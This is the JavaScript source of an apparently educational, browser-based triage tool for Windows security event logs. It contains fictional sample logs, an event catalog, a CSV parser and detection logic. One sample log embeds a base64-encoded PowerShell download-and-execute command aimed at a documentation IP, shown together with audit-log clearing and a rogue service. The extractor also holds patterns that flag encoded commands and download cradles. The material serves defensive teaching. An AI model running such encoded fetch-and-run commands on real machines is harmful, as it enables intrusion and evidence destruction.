/**
 * Windows Security Event Log Triage Tool
 * Educational SOC Workbench — 100% Client-Side Browser Analysis
 */

(function () {
  'use strict';

  // ==========================================================================
  // 1. EMBEDDED DEMO SAMPLES (Safe Fictional Data for Direct Offline Execution)
  // ==========================================================================

  const SAMPLE_NORMAL_CSV = `Level,Date and Time,Source,Event ID,Task Category,User,Computer,Keywords,Message
"Information","10/02/2026 08:30:15 AM","Microsoft-Windows-Security-Auditing","4624","Logon","N/A","DESKTOP-FIN01.corp.internal","Audit Success","An account was successfully logged on.

Subject:
	Security ID:		S-1-5-18
	Account Name:		DESKTOP-FIN01$
	Account Domain:		CORP
	Logon ID:		0x3E7

Logon Information:
	Logon Type:		2
	Restricted Admin Mode:	-
	Virtual Account:		No
	Elevated Token:		No

New Logon:
	Security ID:		S-1-5-21-281928371-192837192-384729182-1002
	Account Name:		mgarcia
	Account Domain:		CORP
	Logon ID:		0x1A2B3C

Network Information:
	Workstation Name:	DESKTOP-FIN01
	Source Network Address:	127.0.0.1
	Source Port:		0
"
"Information","10/02/2026 08:31:00 AM","Microsoft-Windows-Security-Auditing","4688","Process Creation","N/A","DESKTOP-FIN01.corp.internal","Audit Success","A new process has been created.

Creator Subject:
	Security ID:		S-1-5-21-281928371-192837192-384729182-1002
	Account Name:		mgarcia
	Account Domain:		CORP

Process Information:
	New Process ID:		0x14f0
	New Process Name:	C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE
	Token Elevation Type:	TokenElevationTypeDefault (1)
	Creator Process ID:	0x0c88
	Process Command Line:	""C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE""
"
"Information","10/02/2026 08:35:22 AM","Microsoft-Windows-Security-Auditing","4688","Process Creation","N/A","DESKTOP-FIN01.corp.internal","Audit Success","A new process has been created.

Creator Subject:
	Security ID:		S-1-5-21-281928371-192837192-384729182-1002
	Account Name:		mgarcia
	Account Domain:		CORP

Process Information:
	New Process ID:		0x1ab4
	New Process Name:	C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe
	Token Elevation Type:	TokenElevationTypeDefault (1)
	Creator Process ID:	0x14f0
	Process Command Line:	""C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"" --type=utility
"
"Information","10/02/2026 09:00:10 AM","Microsoft-Windows-Security-Auditing","4624","Logon","N/A","DESKTOP-HR02.corp.internal","Audit Success","An account was successfully logged on.

Subject:
	Security ID:		S-1-5-18
	Account Name:		DESKTOP-HR02$
	Account Domain:		CORP
	Logon ID:		0x3E7

Logon Information:
	Logon Type:		2
	Restricted Admin Mode:	-
	Virtual Account:		No
	Elevated Token:		No

New Logon:
	Security ID:		S-1-5-21-281928371-192837192-384729182-1005
	Account Name:		dpatel
	Account Domain:		CORP
	Logon ID:		0x2C4D6E

Network Information:
	Workstation Name:	DESKTOP-HR02
	Source Network Address:	127.0.0.1
	Source Port:		0
"
"Information","10/02/2026 09:15:40 AM","Microsoft-Windows-Security-Auditing","4688","Process Creation","N/A","DESKTOP-HR02.corp.internal","Audit Success","A new process has been created.

Creator Subject:
	Security ID:		S-1-5-21-281928371-192837192-384729182-1005
	Account Name:		dpatel
	Account Domain:		CORP

Process Information:
	New Process ID:		0x21b0
	New Process Name:	C:\\Windows\\System32\\calc.exe
	Token Elevation Type:	TokenElevationTypeDefault (1)
	Creator Process ID:	0x0d12
	Process Command Line:	""C:\\Windows\\System32\\calc.exe""
"`;

  const SAMPLE_GUESSING_CSV = `Level,Date and Time,Source,Event ID,Task Category,User,Computer,Keywords,Message
"Information","10/02/2026 10:11:02 AM","Microsoft-Windows-Security-Auditing","4625","Logon","N/A","CORP-FILE01.corp.internal","Audit Failure","An account failed to log on.

Subject:
	Security ID:		S-1-5-18
	Account Name:		CORP-FILE01$
	Account Domain:		CORP
	Logon ID:		0x3E7

Logon Type:			3

Account For Which Logon Failed:
	Security ID:		S-1-0-0
	Account Name:		jsmith
	Account Domain:		CORP

Failure Information:
	Failure Reason:		Unknown user name or bad password.
	Status:			0xC000006D
	Sub Status:		0xC000006A

Network Information:
	Workstation Name:	ATTACK-BOX
	Source Network Address:	192.168.1.45
	Source Port:		49821
"
"Information","10/02/2026 10:11:15 AM","Microsoft-Windows-Security-Auditing","4625","Logon","N/A","CORP-FILE01.corp.internal","Audit Failure","An account failed to log on.

Subject:
	Security ID:		S-1-5-18
	Account Name:		CORP-FILE01$
	Account Domain:		CORP
	Logon ID:		0x3E7

Logon Type:			3

Account For Which Logon Failed:
	Security ID:		S-1-0-0
	Account Name:		jsmith
	Account Domain:		CORP

Failure Information:
	Failure Reason:		Unknown user name or bad password.
	Status:			0xC000006D
	Sub Status:		0xC000006A

Network Information:
	Workstation Name:	ATTACK-BOX
	Source Network Address:	192.168.1.45
	Source Port:		49822
"
"Information","10/02/2026 10:11:30 AM","Microsoft-Windows-Security-Auditing","4625","Logon","N/A","CORP-FILE01.corp.internal","Audit Failure","An account failed to log on.

Subject:
	Security ID:		S-1-5-18
	Account Name:		CORP-FILE01$
	Account Domain:		CORP
	Logon ID:		0x3E7

Logon Type:			3

Account For Which Logon Failed:
	Security ID:		S-1-0-0
	Account Name:		jsmith
	Account Domain:		CORP

Failure Information:
	Failure Reason:		Unknown user name or bad password.
	Status:			0xC000006D
	Sub Status:		0xC000006A

Network Information:
	Workstation Name:	ATTACK-BOX
	Source Network Address:	192.168.1.45
	Source Port:		49824
"
"Information","10/02/2026 10:11:45 AM","Microsoft-Windows-Security-Auditing","4625","Logon","N/A","CORP-FILE01.corp.internal","Audit Failure","An account failed to log on.

Subject:
	Security ID:		S-1-5-18
	Account Name:		CORP-FILE01$
	Account Domain:		CORP
	Logon ID:		0x3E7

Logon Type:			3

Account For Which Logon Failed:
	Security ID:		S-1-0-0
	Account Name:		jsmith
	Account Domain:		CORP

Failure Information:
	Failure Reason:		Unknown user name or bad password.
	Status:			0xC000006D
	Sub Status:		0xC000006A

Network Information:
	Workstation Name:	ATTACK-BOX
	Source Network Address:	192.168.1.45
	Source Port:		49826
"
"Information","10/02/2026 10:12:01 AM","Microsoft-Windows-Security-Auditing","4625","Logon","N/A","CORP-FILE01.corp.internal","Audit Failure","An account failed to log on.

Subject:
	Security ID:		S-1-5-18
	Account Name:		CORP-FILE01$
	Account Domain:		CORP
	Logon ID:		0x3E7

Logon Type:			3

Account For Which Logon Failed:
	Security ID:		S-1-0-0
	Account Name:		jsmith
	Account Domain:		CORP

Failure Information:
	Failure Reason:		Unknown user name or bad password.
	Status:			0xC000006D
	Sub Status:		0xC000006A

Network Information:
	Workstation Name:	ATTACK-BOX
	Source Network Address:	192.168.1.45
	Source Port:		49828
"
"Information","10/02/2026 10:12:18 AM","Microsoft-Windows-Security-Auditing","4625","Logon","N/A","CORP-FILE01.corp.internal","Audit Failure","An account failed to log on.

Subject:
	Security ID:		S-1-5-18
	Account Name:		CORP-FILE01$
	Account Domain:		CORP
	Logon ID:		0x3E7

Logon Type:			3

Account For Which Logon Failed:
	Security ID:		S-1-0-0
	Account Name:		jsmith
	Account Domain:		CORP

Failure Information:
	Failure Reason:		Unknown user name or bad password.
	Status:			0xC000006D
	Sub Status:		0xC000006A

Network Information:
	Workstation Name:	ATTACK-BOX
	Source Network Address:	192.168.1.45
	Source Port:		49830
"
"Information","10/02/2026 10:12:45 AM","Microsoft-Windows-Security-Auditing","4624","Logon","N/A","CORP-FILE01.corp.internal","Audit Success","An account was successfully logged on.

Subject:
	Security ID:		S-1-5-18
	Account Name:		CORP-FILE01$
	Account Domain:		CORP
	Logon ID:		0x3E7

Logon Information:
	Logon Type:		3
	Restricted Admin Mode:	-
	Virtual Account:		No
	Elevated Token:		Yes

New Logon:
	Security ID:		S-1-5-21-281928371-192837192-384729182-1010
	Account Name:		jsmith
	Account Domain:		CORP
	Logon ID:		0x4F5E6D

Network Information:
	Workstation Name:	ATTACK-BOX
	Source Network Address:	192.168.1.45
	Source Port:		49835
"`;

  const SAMPLE_PERSISTENCE_CSV = `Level,Date and Time,Source,Event ID,Task Category,User,Computer,Keywords,Message
"Information","10/02/2026 02:14:10 PM","Microsoft-Windows-Security-Auditing","4720","User Account Management","N/A","CORP-DC01.corp.internal","Audit Success","A user account was created.

Subject:
	Security ID:		S-1-5-21-281928371-192837192-384729182-500
	Account Name:		Administrator
	Account Domain:		CORP
	Logon ID:		0x45210

New Account:
	Security ID:		S-1-5-21-281928371-192837192-384729182-1099
	Account Name:		temp-admin
	Account Domain:		CORP

Attributes:
	SAM Account Name:	temp-admin
	Display Name:		Temporary Administrator
	User Principal Name:	temp-admin@corp.internal
	Account Control:	Account Enabled
"
"Information","10/02/2026 02:15:32 PM","Microsoft-Windows-Security-Auditing","4732","User Account Management","N/A","CORP-DC01.corp.internal","Audit Success","A member was added to a security-enabled local group.

Subject:
	Security ID:		S-1-5-21-281928371-192837192-384729182-500
	Account Name:		Administrator
	Account Domain:		CORP
	Logon ID:		0x45210

Target Account:
	Security ID:		S-1-5-32-544
	Group Name:		Administrators
	Group Domain:		Builtin

Member:
	Security ID:		S-1-5-21-281928371-192837192-384729182-1099
	Member Name:		temp-admin
"
"Information","10/02/2026 02:20:00 PM","Microsoft-Windows-Security-Auditing","4624","Logon","N/A","CORP-DC01.corp.internal","Audit Success","An account was successfully logged on.

Subject:
	Security ID:		S-1-5-18
	Account Name:		CORP-DC01$
	Account Domain:		CORP
	Logon ID:		0x3E7

Logon Information:
	Logon Type:		10
	Restricted Admin Mode:	-
	Virtual Account:		No
	Elevated Token:		Yes

New Logon:
	Security ID:		S-1-5-21-281928371-192837192-384729182-1099
	Account Name:		temp-admin
	Account Domain:		CORP
	Logon ID:		0x9B8A7C

Network Information:
	Workstation Name:	REMOTE-MGMT
	Source Network Address:	10.10.10.25
	Source Port:		51230
"`;

  const SAMPLE_MIXED_CSV = `Level,Date and Time,Source,Event ID,Task Category,User,Computer,Keywords,Message
"Information","10/02/2026 11:40:10 PM","Microsoft-Windows-Security-Auditing","4625","Logon","N/A","CORP-DC01.corp.internal","Audit Failure","An account failed to log on.

Subject:
	Security ID:		S-1-5-18
	Account Name:		CORP-DC01$
	Account Domain:		CORP
	Logon ID:		0x3E7

Logon Type:			3

Account For Which Logon Failed:
	Security ID:		S-1-0-0
	Account Name:		svc-backup
	Account Domain:		CORP

Failure Information:
	Failure Reason:		Unknown user name or bad password.
	Status:			0xC000006D
	Sub Status:		0xC000006A

Network Information:
	Workstation Name:	EXT-VPN-GATEWAY
	Source Network Address:	198.51.100.77
	Source Port:		60124
"
"Information","10/02/2026 11:40:25 PM","Microsoft-Windows-Security-Auditing","4625","Logon","N/A","CORP-DC01.corp.internal","Audit Failure","An account failed to log on.

Subject:
	Security ID:		S-1-5-18
	Account Name:		CORP-DC01$
	Account Domain:		CORP
	Logon ID:		0x3E7

Logon Type:			3

Account For Which Logon Failed:
	Security ID:		S-1-0-0
	Account Name:		svc-backup
	Account Domain:		CORP

Failure Information:
	Failure Reason:		Unknown user name or bad password.
	Status:			0xC000006D
	Sub Status:		0xC000006A

Network Information:
	Workstation Name:	EXT-VPN-GATEWAY
	Source Network Address:	198.51.100.77
	Source Port:		60128
"
"Information","10/02/2026 11:40:40 PM","Microsoft-Windows-Security-Auditing","4625","Logon","N/A","CORP-DC01.corp.internal","Audit Failure","An account failed to log on.

Subject:
	Security ID:		S-1-5-18
	Account Name:		CORP-DC01$
	Account Domain:		CORP
	Logon ID:		0x3E7

Logon Type:			3

Account For Which Logon Failed:
	Security ID:		S-1-0-0
	Account Name:		svc-backup
	Account Domain:		CORP

Failure Information:
	Failure Reason:		Unknown user name or bad password.
	Status:			0xC000006D
	Sub Status:		0xC000006A

Network Information:
	Workstation Name:	EXT-VPN-GATEWAY
	Source Network Address:	198.51.100.77
	Source Port:		60132
"
"Information","10/02/2026 11:41:00 PM","Microsoft-Windows-Security-Auditing","4625","Logon","N/A","CORP-DC01.corp.internal","Audit Failure","An account failed to log on.

Subject:
	Security ID:		S-1-5-18
	Account Name:		CORP-DC01$
	Account Domain:		CORP
	Logon ID:		0x3E7

Logon Type:			3

Account For Which Logon Failed:
	Security ID:		S-1-0-0
	Account Name:		svc-backup
	Account Domain:		CORP

Failure Information:
	Failure Reason:		Unknown user name or bad password.
	Status:			0xC000006D
	Sub Status:		0xC000006A

Network Information:
	Workstation Name:	EXT-VPN-GATEWAY
	Source Network Address:	198.51.100.77
	Source Port:		60136
"
"Information","10/02/2026 11:41:20 PM","Microsoft-Windows-Security-Auditing","4625","Logon","N/A","CORP-DC01.corp.internal","Audit Failure","An account failed to log on.

Subject:
	Security ID:		S-1-5-18
	Account Name:		CORP-DC01$
	Account Domain:		CORP
	Logon ID:		0x3E7

Logon Type:			3

Account For Which Logon Failed:
	Security ID:		S-1-0-0
	Account Name:		svc-backup
	Account Domain:		CORP

Failure Information:
	Failure Reason:		Unknown user name or bad password.
	Status:			0xC000006D
	Sub Status:		0xC000006A

Network Information:
	Workstation Name:	EXT-VPN-GATEWAY
	Source Network Address:	198.51.100.77
	Source Port:		60140
"
"Information","10/02/2026 11:42:05 PM","Microsoft-Windows-Security-Auditing","4624","Logon","N/A","CORP-DC01.corp.internal","Audit Success","An account was successfully logged on.

Subject:
	Security ID:		S-1-5-18
	Account Name:		CORP-DC01$
	Account Domain:		CORP
	Logon ID:		0x3E7

Logon Information:
	Logon Type:		3
	Restricted Admin Mode:	-
	Virtual Account:		No
	Elevated Token:		Yes

New Logon:
	Security ID:		S-1-5-21-281928371-192837192-384729182-1055
	Account Name:		svc-backup
	Account Domain:		CORP
	Logon ID:		0x7A9B1C

Network Information:
	Workstation Name:	EXT-VPN-GATEWAY
	Source Network Address:	198.51.100.77
	Source Port:		60155
"
"Information","10/02/2026 11:43:10 PM","Microsoft-Windows-Security-Auditing","4720","User Account Management","N/A","CORP-DC01.corp.internal","Audit Success","A user account was created.

Subject:
	Security ID:		S-1-5-21-281928371-192837192-384729182-1055
	Account Name:		svc-backup
	Account Domain:		CORP
	Logon ID:		0x7A9B1C

New Account:
	Security ID:		S-1-5-21-281928371-192837192-384729182-1188
	Account Name:		sys-updater
	Account Domain:		CORP

Attributes:
	SAM Account Name:	sys-updater
	Display Name:		System Updater Service
"
"Information","10/02/2026 11:43:45 PM","Microsoft-Windows-Security-Auditing","4732","User Account Management","N/A","CORP-DC01.corp.internal","Audit Success","A member was added to a security-enabled local group.

Subject:
	Security ID:		S-1-5-21-281928371-192837192-384729182-1055
	Account Name:		svc-backup
	Account Domain:		CORP
	Logon ID:		0x7A9B1C

Target Account:
	Security ID:		S-1-5-32-544
	Group Name:		Administrators
	Group Domain:		Builtin

Member:
	Security ID:		S-1-5-21-281928371-192837192-384729182-1188
	Member Name:		sys-updater
"
"Information","10/02/2026 11:44:30 PM","Microsoft-Windows-System","7045","Service Control Manager","N/A","CORP-DC01.corp.internal","None","A service was installed in the system.

Service Name:  WindowsHealthMonitor
Service File Name:  C:\\Users\\Public\\monitor.exe
Service Type:  user mode service
Service Start Type:  auto start
Service Account:  LocalSystem
"
"Information","10/02/2026 11:45:15 PM","Microsoft-Windows-PowerShell","4104","Execute a Remote Command","CORP\\svc-backup","CORP-DC01.corp.internal","None","Creating Scriptblock text (1 of 1):
$payload = [System.Convert]::FromBase64String('SUVYKEl3ciBodHRwOi8vMTk4LjUxLjEwMC43Ny9wLnBzMSk=');
powershell.exe -NonInteractive -ExecutionPolicy Bypass -enc $payload

ScriptBlock ID: b45e0d42-8c8a-4d43-9821-4f12d8a87c12
Path: 
"
"Information","10/02/2026 11:47:00 PM","Microsoft-Windows-Security-Auditing","1102","Audit Log Cleared","CORP\\svc-backup","CORP-DC01.corp.internal","Audit Success","The audit log was cleared.
Subject:
	Security ID:		S-1-5-21-281928371-192837192-384729182-1055
	Account Name:		svc-backup
	Account Domain:		CORP
	Logon ID:		0x7A9B1C
Client:
	Process ID:		0x15c0
	Process Name:		C:\\Windows\\System32\\wevtutil.exe
"`;

  // ==========================================================================
  // 2. EVENT CATALOG & SOC KNOWLEDGE
  // ==========================================================================

  const EVENT_CATALOG = {
    '4624': {
      title: 'Successful Logon',
      category: 'Authentication',
      defaultPriority: 'Informational',
      summary: 'A user account authenticated successfully on this system.',
      analystContext: 'Successful logins are essential context. When correlated with preceding failures or followed by administrative actions, they help determine compromise.'
    },
    '4625': {
      title: 'Failed Logon',
      category: 'Authentication',
      defaultPriority: 'Informational',
      summary: 'An authentication attempt failed.',
      analystContext: 'Single failures are routine (e.g. typos, expired cached passwords). Repeated failures or automated intervals warrant investigation.'
    },
    '4720': {
      title: 'User Account Created',
      category: 'Account Management',
      defaultPriority: 'Medium',
      summary: 'A new Windows user account was provisioned.',
      analystContext: 'Account creation can be authorized IT provisioning or an attacker attempting to establish persistence. Verify against change tickets.'
    },
    '4726': {
      title: 'User Account Deleted',
      category: 'Account Management',
      defaultPriority: 'Low',
      summary: 'A user account was deleted from the system.',
      analystContext: 'Could be standard offboarding or an attacker removing temporary accounts used during an intrusion.'
    },
    '4728': {
      title: 'Member Added to Global Security Group',
      category: 'Privilege Management',
      defaultPriority: 'Medium',
      summary: 'A user was added to a global security group.',
      analystContext: 'Global groups often control access across Active Directory domains (e.g. Domain Admins).'
    },
    '4732': {
      title: 'Member Added to Local Security Group',
      category: 'Privilege Management',
      defaultPriority: 'Medium',
      summary: 'A user was granted membership in a local security group.',
      analystContext: 'Check whether the group is "Administrators" or "Remote Desktop Users". Granting admin rights allows complete machine takeover.'
    },
    '1102': {
      title: 'Security Audit Log Cleared',
      category: 'Defense Evasion',
      defaultPriority: 'High',
      summary: 'The Windows Security audit log was cleared.',
      analystContext: 'Audit clearing can happen during testing or maintenance, but is strongly associated with attackers attempting to destroy evidence.'
    },
    '4688': {
      title: 'Process Created',
      category: 'Process Execution',
      defaultPriority: 'Informational',
      summary: 'A new process was spawned.',
      analystContext: 'Shows executable path, parent process, and command line arguments if command-line auditing is enabled.'
    },
    '4104': {
      title: 'PowerShell Script Block Logging',
      category: 'Script Execution',
      defaultPriority: 'Low',
      summary: 'Executed PowerShell script block captured.',
      analystContext: 'Captures full script text even when executed through encoded commands or download cradles.'
    },
    '7045': {
      title: 'New Service Installed',
      category: 'Persistence',
      defaultPriority: 'Medium',
      summary: 'A new Windows service was registered with the Service Control Manager.',
      analystContext: 'Services run with elevated system privileges (often LocalSystem) and are commonly used by attackers for persistence.'
    }
  };

  const DEFAULT_CONFIG = {
    failedThreshold: 5,
    adminKeywords: ['administrators', 'domain admins', 'enterprise admins', 'remote desktop users']
  };

  // State
  let currentConfig = { ...DEFAULT_CONFIG };
  let parsedEvents = [];
  let filteredEvents = [];
  let triageFindings = [];
  let currentPage = 1;
  const pageSize = 15;

  // ==========================================================================
  // 3. UTILITY & SECURITY SANITIZATION
  // ==========================================================================

  /**
   * Safely escapes HTML special characters to prevent Cross-Site Scripting (XSS).
   * @param {string} str
   * @returns {string}
   */
  function escapeHtml(str) {
    if (str === null || str === undefined) return '';
    return String(str)
      .replace(/&/g, '&amp;')
      .replace(/</g, '&lt;')
      .replace(/>/g, '&gt;')
      .replace(/"/g, '&quot;')
      .replace(/'/g, '&#039;');
  }

  /**
   * Clean string by trimming whitespace and trailing delimiters
   */
  function cleanStr(str) {
    if (!str) return '';
    return String(str).trim();
  }

  // ==========================================================================
  // 4. RFC-4180 COMPLIANT CSV PARSER
  // ==========================================================================

  /**
   * Robust CSV parser that correctly handles quoted multi-line message fields,
   * embedded commas, and escaped quotes ("").
   * @param {string} text
   * @returns {Array<Array<string>>}
   */
  function parseCsvTokens(text) {
    const rows = [];
    let currentRow = [];
    let currentField = '';
    let inQuotes = false;
    let i = 0;
    const len = text.length;

    while (i < len) {
      const char = text[i];
      const nextChar = i + 1 < len ? text[i + 1] : null;

      if (inQuotes) {
        if (char === '"') {
          if (nextChar === '"') {
            // Escaped quote
            currentField += '"';
            i += 2;
            continue;
          } else {
            // End of quotes
            inQuotes = false;
            i++;
            continue;
          }
        } else {
          currentField += char;
          i++;
          continue;
        }
      } else {
        if (char === '"') {
          inQuotes = true;
          i++;
          continue;
        } else if (char === ',') {
          currentRow.push(currentField);
          currentField = '';
          i++;
          continue;
        } else if (char === '\r') {
          if (nextChar === '\n') {
            i++;
          }
          currentRow.push(currentField);
          currentField = '';
          rows.push(currentRow);
          currentRow = [];
          i++;
          continue;
        } else if (char === '\n') {
          currentRow.push(currentField);
          currentField = '';
          rows.push(currentRow);
          currentRow = [];
          i++;
          continue;
        } else {
          currentField += char;
          i++;
          continue;
        }
      }
    }

    // Flush final field/row
    if (currentField.length > 0 || currentRow.length > 0) {
      currentRow.push(currentField);
      rows.push(currentRow);
    }

    return rows;
  }

  /**
   * Normalizes header strings by lowercasing and removing non-alphanumeric chars.
   */
  function normalizeHeaderKey(key) {
    return String(key || '').toLowerCase().replace(/[^a-z0-9]/g, '');
  }

  /**
   * Maps CSV rows to structured event objects with defensive tolerance for column variations.
   */
  function mapCsvRowsToEvents(rows) {
    if (!rows || rows.length < 2) {
      throw new Error('The uploaded CSV file is empty or does not contain header and data rows.');
    }

    const headerRow = rows[0];
    const headerMap = {};

    headerRow.forEach((colName, index) => {
      const normalized = normalizeHeaderKey(colName);
      if (normalized) {
        headerMap[normalized] = index;
      }
    });

    // Helper to find column index matching several potential names
    function findColIndex(possibleNames) {
      for (const name of possibleNames) {
        const norm = normalizeHeaderKey(name);
        if (headerMap[norm] !== undefined) {
          return headerMap[norm];
        }
      }
      return -1;
    }

    const idxEventId = findColIndex(['event id', 'eventid', 'id', 'event_id', 'event']);
    const idxTime = findColIndex(['date and time', 'timecreated', 'timestamp', 'date', 'datetime', 'time']);
    const idxLevel = findColIndex(['level', 'leveldisplayname', 'severity']);
    const idxSource = findColIndex(['source', 'providername', 'provider']);
    const idxTask = findColIndex(['task category', 'task', 'taskcategory']);
    const idxUser = findColIndex(['user', 'username', 'account', 'user name']);
    const idxComputer = findColIndex(['computer', 'computername', 'machinename', 'host']);
    const idxMessage = findColIndex(['message', 'description', 'details', 'formattedmessage']);

    if (idxEventId === -1 && idxMessage === -1) {
      throw new Error(
        'Could not find an "Event ID" or "Message" column in this file. Please ensure this is an export from Windows Event Viewer.'
      );
    }

    const events = [];

    for (let r = 1; r < rows.length; r++) {
      const row = rows[r];
      if (row.length === 0 || (row.length === 1 && !row[0].trim())) {
        continue; // skip blank rows
      }

      const rawEventId = idxEventId !== -1 && row[idxEventId] ? row[idxEventId].trim() : '';
      const rawTime = idxTime !== -1 && row[idxTime] ? row[idxTime].trim() : 'Unknown';
      const rawLevel = idxLevel !== -1 && row[idxLevel] ? row[idxLevel].trim() : 'Information';
      const rawSource = idxSource !== -1 && row[idxSource] ? row[idxSource].trim() : 'Security';
      const rawTask = idxTask !== -1 && row[idxTask] ? row[idxTask].trim() : '';
      const rawUser = idxUser !== -1 && row[idxUser] ? row[idxUser].trim() : '';
      const rawComputer = idxComputer !== -1 && row[idxComputer] ? row[idxComputer].trim() : '';
      const rawMessage = idxMessage !== -1 && row[idxMessage] ? row[idxMessage] : '';

      // Deep telemetry extraction from Message field
      const telemetry = extractTelemetry(rawEventId, rawMessage, rawUser, rawComputer);

      // Event ID fallback from message if column missing
      let finalEventId = rawEventId;
      if (!finalEventId && telemetry.extractedEventId) {
        finalEventId = telemetry.extractedEventId;
      }
      finalEventId = finalEventId.replace(/[^0-9]/g, ''); // Extract numeric ID

      const catalogEntry = EVENT_CATALOG[finalEventId] || {
        title: `Windows Event ${finalEventId || 'Unknown'}`,
        category: rawTask || 'System Event',
        defaultPriority: 'Informational',
        summary: 'Standard Windows operational event.',
        analystContext: 'Review the details to determine relevance.'
      };

      events.push({
        id: `ev-${r}`,
        rowIndex: r,
        eventId: finalEventId || 'Unknown',
        timestamp: rawTime,
        level: rawLevel,
        source: rawSource,
        task: rawTask || catalogEntry.category,
        catalog: catalogEntry,
        user: telemetry.accountName || (rawUser !== 'N/A' && rawUser ? rawUser : 'SYSTEM'),
        subjectUser: telemetry.subjectUser,
        targetUser: telemetry.targetUser,
        computer: rawComputer || telemetry.workstation || 'LocalHost',
        sourceIp: telemetry.sourceIp || '',
        workstation: telemetry.workstation || '',
        logonType: telemetry.logonType || '',
        groupName: telemetry.groupName || '',
        processName: telemetry.processName || '',
        commandLine: telemetry.commandLine || '',
        serviceName: telemetry.serviceName || '',
        failureReason: telemetry.failureReason || '',
        failureStatus: telemetry.failureStatus || '',
        rawMessage: rawMessage,
        telemetry: telemetry
      });
    }

    return events;
  }

  /**
   * Uses regular expressions to extract structured fields from unstructured Event Viewer text
   */
  function extractTelemetry(eventId, msg, defaultUser, defaultComputer) {
    const tele = {
      accountName: '',
      subjectUser: '',
      targetUser: '',
      sourceIp: '',
      workstation: '',
      logonType: '',
      groupName: '',
      processName: '',
      commandLine: '',
      serviceName: '',
      failureReason: '',
      failureStatus: '',
      isObfuscatedPowerShell: false,
      extractedEventId: null
    };

    if (!msg) return tele;

    // Try finding Event ID inside message if needed
    const idMatch = msg.match(/Event\s*ID:\s*(\d{4,5})/i);
    if (idMatch) {
      tele.extractedEventId = idMatch[1];
    }

    // Source IP / Network Address
    const ipMatch = msg.match(/(?:Source Network Address|Client Address|IpAddress|Network Information:\s*Source Address)[\s:]+([^\r\n\t]+)/i);
    if (ipMatch) {
      const ip = ipMatch[1].trim();
      if (ip && ip !== '-' && ip !== '::1') {
        tele.sourceIp = ip;
      }
    }

    // Workstation / Caller Computer
    const wsMatch = msg.match(/(?:Workstation Name|Caller Computer Name)[\s:]+([^\r\n\t]+)/i);
    if (wsMatch) {
      const ws = wsMatch[1].trim();
      if (ws && ws !== '-') {
        tele.workstation = ws;
      }
    }

    // Logon Type
    const ltMatch = msg.match(/Logon Type[\s:]+(\d+)/i);
    if (ltMatch) {
      tele.logonType = ltMatch[1].trim();
    }

    // Failure Information
    const frMatch = msg.match(/Failure Reason[\s:]+([^\r\n\t]+)/i);
    if (frMatch) {
      tele.failureReason = frMatch[1].trim();
    }
    const fsMatch = msg.match(/Sub Status[\s:]+(0x[0-9a-fA-F]+)/i) || msg.match(/Status[\s:]+(0x[0-9a-fA-F]+)/i);
    if (fsMatch) {
      tele.failureStatus = fsMatch[1].trim();
    }

    // Process Name & Command Line
    const procMatch = msg.match(/(?:New Process Name|Process Name)[\s:]+([^\r\n\t]+)/i);
    if (procMatch) {
      tele.processName = procMatch[1].trim();
    }
    const cmdMatch = msg.match(/Process Command Line[\s:]+([^\r\n\t]+)/i);
    if (cmdMatch) {
      tele.commandLine = cmdMatch[1].trim();
    }

    // Service Name (7045)
    const svcMatch = msg.match(/Service Name[\s:]+([^\r\n\t]+)/i);
    if (svcMatch) {
      tele.serviceName = svcMatch[1].trim();
    }

    // Group Name (4728, 4732)
    const grpMatch = msg.match(/Group Name[\s:]+([^\r\n\t]+)/i);
    if (grpMatch) {
      tele.groupName = grpMatch[1].trim();
    }

    // Specific Account Name extraction based on Windows Security Event formatting
    // For 4625: Look under "Account For Which Logon Failed"
    const failedAccountMatch = msg.match(/Account For Which Logon Failed:[\s\S]*?Account Name[\s:]+([^\r\n\t]+)/i);
    if (failedAccountMatch) {
      tele.targetUser = failedAccountMatch[1].trim();
    }

    // For 4624: Look under "New Logon:"
    const newLogonMatch = msg.match(/New Logon:[\s\S]*?Account Name[\s:]+([^\r\n\t]+)/i);
    if (newLogonMatch) {
      tele.targetUser = newLogonMatch[1].trim();
    }

    // For 4720: Look under "New Account:"
    const newAcctMatch = msg.match(/New Account:[\s\S]*?Account Name[\s:]+([^\r\n\t]+)/i);
    if (newAcctMatch) {
      tele.targetUser = newAcctMatch[1].trim();
    }

    // For 4732/4728: Look under "Member:"
    const memberMatch = msg.match(/Member:[\s\S]*?Member Name[\s:]+([^\r\n\t]+)/i) || msg.match(/Member:[\s\S]*?Security ID[\s:]+([^\r\n\t]+)/i);
    if (memberMatch) {
      tele.targetUser = memberMatch[1].trim();
    }

    // Subject Account
    const subjectMatch = msg.match(/Subject:[\s\S]*?Account Name[\s:]+([^\r\n\t]+)/i);
    if (subjectMatch) {
      tele.subjectUser = subjectMatch[1].trim();
    }

    // Fallback Account Name
    if (tele.targetUser && tele.targetUser !== '-') {
      tele.accountName = tele.targetUser;
    } else if (tele.subjectUser && tele.subjectUser !== '-' && !tele.subjectUser.endsWith('$')) {
      tele.accountName = tele.subjectUser;
    } else if (defaultUser && defaultUser !== 'N/A' && defaultUser !== '-') {
      tele.accountName = defaultUser.replace(/.*\\/, ''); // remove domain prefix
    } else {
      tele.accountName = tele.subjectUser || 'SYSTEM';
    }

    // Clean accountName of domain prefix if present
    if (tele.accountName.includes('\\')) {
      tele.accountName = tele.accountName.split('\\')[1];
    }

    // Check for Obfuscated PowerShell / Base64 patterns (4104 or command line)
    const scriptText = msg + ' ' + tele.commandLine;
    if (
      /FromBase64String/i.test(scriptText) ||
      /-enc(?:odedcommand)?\s+[A-Za-z0-9+/=]{16,}/i.test(scriptText) ||
      /IEX\s*\(/i.test(scriptText) ||
      /DownloadString/i.test(scriptText)
    ) {
      tele.isObfuscatedPowerShell = true;
    }

    return tele;
  }

  // ==========================================================================
  // 5. TRIAGE & CORRELATION ENGINE
  // ==========================================================================

  /**
   * Analyzes parsed events, runs correlation rules, and computes explainable score.
   */
  function runSecurityTriage(events, config) {
    const findings = [];
    const scoreItems = [];
    let totalScore = 0;

    // Helper counts
    let totalSuccessLogons = 0;
    let totalFailedLogons = 0;
    let totalAccountsCreated = 0;
    let totalPrivilegeChanges = 0;
    let totalAuditCleared = 0;

    // Index events by account
    const failedByAccount = {}; // account -> array of events
    const successByAccount = {}; // account -> array of events
    const createdAccounts = new Set();
    const createdEvents = [];
    const privilegeEvents = [];
    const auditClearEvents = [];
    const obfuscatedPowerShellEvents = [];
